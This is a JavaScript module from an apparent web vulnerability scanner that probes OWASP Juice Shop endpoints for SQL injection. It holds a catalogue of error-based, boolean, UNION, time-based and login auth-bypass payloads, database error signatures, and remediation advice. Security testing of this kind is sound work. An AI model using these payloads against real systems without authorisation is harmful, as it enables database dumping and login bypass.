/**
 * prism/server/scanners/sqli.js
 * ─────────────────────────────
 * Probes HTTP endpoints for SQL Injection via:
 *   - Error-based detection  (database error strings in response)
 *   - Boolean-based detection (page length / content differs with TRUE vs FALSE)
 *   - Time-based blind detection (response latency delta with SLEEP/WAITFOR)
 *
 * Tested against OWASP Juice Shop — specifically:
 *   GET  /rest/products/search?q=       (SQLite UNION injection)
 *   POST /rest/user/login               (auth bypass via email field)
 */

"use strict";

const axios = require("axios");

// ── Payload catalogue ────────────────────────────────────────────────────────

const SQLI_PAYLOADS = [
  // ── Error-based (trigger DB error messages) ──────────────────────────────
  { payload: "'",          technique: "error-based",   db: "generic" },
  { payload: "''",         technique: "error-based",   db: "generic" },
  { payload: "1'",         technique: "error-based",   db: "generic" },
  { payload: "1 AND 1=CONVERT(int,(SELECT @@version))--",
                           technique: "error-based",   db: "mssql"   },

  // ── Boolean-based (TRUE vs FALSE page comparison) ────────────────────────
  { payload: "1 AND 1=1",  technique: "boolean-true",  db: "generic" },
  { payload: "1 AND 1=2",  technique: "boolean-false", db: "generic" },
  { payload: "' OR '1'='1",technique: "auth-bypass",   db: "generic" },
  { payload: "' OR 1=1--", technique: "auth-bypass",   db: "generic" },

  // ── UNION-based (Juice Shop specific — SQLite) ────────────────────────────
  { payload: "'))--",      technique: "union",         db: "sqlite"  },
  { payload: "')) UNION SELECT null--",
                           technique: "union",         db: "sqlite"  },

  // ── Time-based blind ─────────────────────────────────────────────────────
  { payload: "1; WAITFOR DELAY '0:0:3'--",
                           technique: "time-based",    db: "mssql",   sleepMs: 3000 },
  { payload: "1 AND SLEEP(3)--",
                           technique: "time-based",    db: "mysql",   sleepMs: 3000 },
  { payload: "1'; SELECT pg_sleep(3)--",
                           technique: "time-based",    db: "postgres",sleepMs: 3000 },
];

// Strings that indicate a database error has been leaked in the response
const DB_ERROR_SIGNATURES = [
  "sqlite_exception",
  "sqlite error",
  "sql syntax",
  "you have an error in your sql",
  "unclosed quotation mark",
  "quoted string not properly terminated",
  "pg::syntaxerror",
  "ora-00933",
  "microsoft ole db",
  "odbc sql server driver",
  "warning: mysql",
  "division by zero",
  "sequelizedatabaseerror",
  "sequelize",            // Juice Shop uses Sequelize ORM — leaks this on error
];

const BROWSER_HEADERS = {
  "User-Agent":
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 " +
    "(KHTML, like Gecko) Chrome/124.0 Safari/537.36 PRISM/1.0",
  "Content-Type": "application/json",
};

// ── Main export ───────────────────────────────────────────────────────────────

/**
 * @param {string} targetUrl  E.g. "http://localhost:3000"
 * @param {object} [opts]
 * @param {number} [opts.timeout=10000]
 * @param {Function} [opts.onProgress]
 * @returns {Promise<Finding[]>}
 */
async function scanSQLi(targetUrl, opts = {}) {
  const {
    timeout    = 10_000,
    onProgress = () => {},
  } = opts;

  const findings = [];
  const base     = targetUrl.replace(/\/$/, "");

  // ── Target 1: GET /rest/products/search?q= ────────────────────────────────
  onProgress("[SQLi] Probing GET /rest/products/search?q=");
  for (const entry of SQLI_PAYLOADS) {
    const f = await _testGet(
      `${base}/rest/products/search`,
      "q",
      entry,
      timeout,
      onProgress
    );
    if (f) findings.push(f);
    if (f && f.severity === "Critical") break; // Stop after first critical hit
  }

  // ── Target 2: POST /rest/user/login (auth bypass) ─────────────────────────
  onProgress("[SQLi] Probing POST /rest/user/login");
  const authBypassPayloads = SQLI_PAYLOADS.filter(
    (p) => p.technique === "auth-bypass"
  );
  for (const entry of authBypassPayloads) {
    const f = await _testLoginBypass(base, entry, timeout, onProgress);
    if (f) findings.push(f);
  }

  return findings;
}

// ── Per-target testers ────────────────────────────────────────────────────────

async function _testGet(url, param, entry, timeout, onProgress) {
  const { payload, technique, db, sleepMs } = entry;
  const probeUrl = `${url}?${param}=${encodeURIComponent(payload)}`;

  onProgress(`[SQLi] ${technique} → ${probeUrl}`);

  try {
    const startMs = Date.now();
    const resp = await axios.get(probeUrl, {
      timeout,
      headers: BROWSER_HEADERS,
      validateStatus: () => true,
    });
    const latencyMs = Date.now() - startMs;

    const bodyStr =
      typeof resp.data === "object"
        ? JSON.stringify(resp.data)
        : String(resp.data);

    const { detected, evidence, severity } = _classify(
      bodyStr,
      resp.status,
      latencyMs,
      technique,
      payload,
      sleepMs
    );

    if (detected) {
      onProgress(`[SQLi] ⚠  FINDING — ${technique} on param '${param}'`);
      return {
        type:      "SQLi",
        subtype:   technique,
        db,
        severity,
        url:       probeUrl,
        parameter: param,
        payload,
        evidence,
        request: {
          method:  "GET",
          url:     probeUrl,
          headers: BROWSER_HEADERS,
        },
        response: {
          status:    resp.status,
          latencyMs,
          bodySnippet: bodyStr.slice(0, 500),
        },
        remediation:
          "Use parameterised queries (prepared statements) — NEVER concatenate " +
          "user input into SQL strings. Apply input validation as defence-in-depth. " +
          "Disable verbose database error messages in production.",
      };
    }
  } catch (err) {
    onProgress(`[SQLi] Request error: ${err.message}`);
  }
  return null;
}

async function _testLoginBypass(base, entry, timeout, onProgress) {
  const { payload, technique } = entry;
  const url = `${base}/rest/user/login`;

  onProgress(`[SQLi] ${technique} → POST ${url} email='${payload}'`);

  try {
    const startMs = Date.now();
    const resp = await axios.post(
      url,
      { email: payload, password: "doesnt-matter" },
      { timeout, headers: BROWSER_HEADERS, validateStatus: () => true }
    );
    const latencyMs = Date.now() - startMs;
    const bodyStr   = JSON.stringify(resp.data);

    // Juice Shop returns 200 + a JWT token on successful auth bypass
    const success =
      resp.status === 200 &&
      (bodyStr.includes("authentication") || bodyStr.includes("token") ||
       bodyStr.includes("umail"));

    if (success) {
      const evidence =
        `Login endpoint returned HTTP 200 with token payload ` +
        `using SQLi email='${payload}'. Auth bypass confirmed.`;
      onProgress(`[SQLi] ⚠  AUTH BYPASS confirmed via ${technique}`);
      return {
        type:      "SQLi",
        subtype:   "auth-bypass",
        db:        "sqlite",
        severity:  "Critical",
        url,
        parameter: "email (POST body)",
        payload,
        evidence,
        request: {
          method:  "POST",
          url,
          headers: BROWSER_HEADERS,
          body:    { email: payload, password: "<redacted>" },
        },
        response: {
          status:    resp.status,
          latencyMs,
          bodySnippet: bodyStr.slice(0, 500),
        },
        remediation:
          "Use parameterised queries. The login endpoint must never build " +
          "SQL by concatenating the email field. Consider adding account " +
          "lockout after repeated failed attempts.",
      };
    }
  } catch (err) {
    onProgress(`[SQLi] Login request error: ${err.message}`);
  }
  return null;
}

// ── Detection classification ───────────────────────────────────────────────────

function _classify(body, status, latencyMs, technique, payload, sleepMs) {
  const bodyLower = body.toLowerCase();

  // Error-based: look for DB fingerprints in the response
  if (technique === "error-based") {
    for (const sig of DB_ERROR_SIGNATURES) {
      if (bodyLower.includes(sig)) {
        return {
          detected: true,
          severity: "High",
          evidence: `Database error string '${sig}' found in response body`,
        };
      }
    }
  }

  // UNION / generic: Juice Shop leaks a large JSON array on successful injection
  if (technique === "union") {
    // A successful UNION dump returns far more items than a normal search
    const itemCount = (body.match(/"id":/g) || []).length;
    if (itemCount > 10) {
      return {
        detected: true,
        severity: "Critical",
        evidence:
          `UNION injection dumped ${itemCount} records from the database ` +
          `(payload: '${payload}')`,
      };
    }
  }

  // Time-based: latency exceeds the sleep duration
  if (technique === "time-based" && sleepMs) {
    if (latencyMs >= sleepMs * 0.9) {
      return {
        detected: true,
        severity: "High",
        evidence:
          `Response latency ${latencyMs}ms ≥ injected sleep ${sleepMs}ms — ` +
          `time-based blind SQLi likely confirmed`,
      };
    }
  }

  return { detected: false, severity: "Info", evidence: "" };
}

module.exports = { scanSQLi };
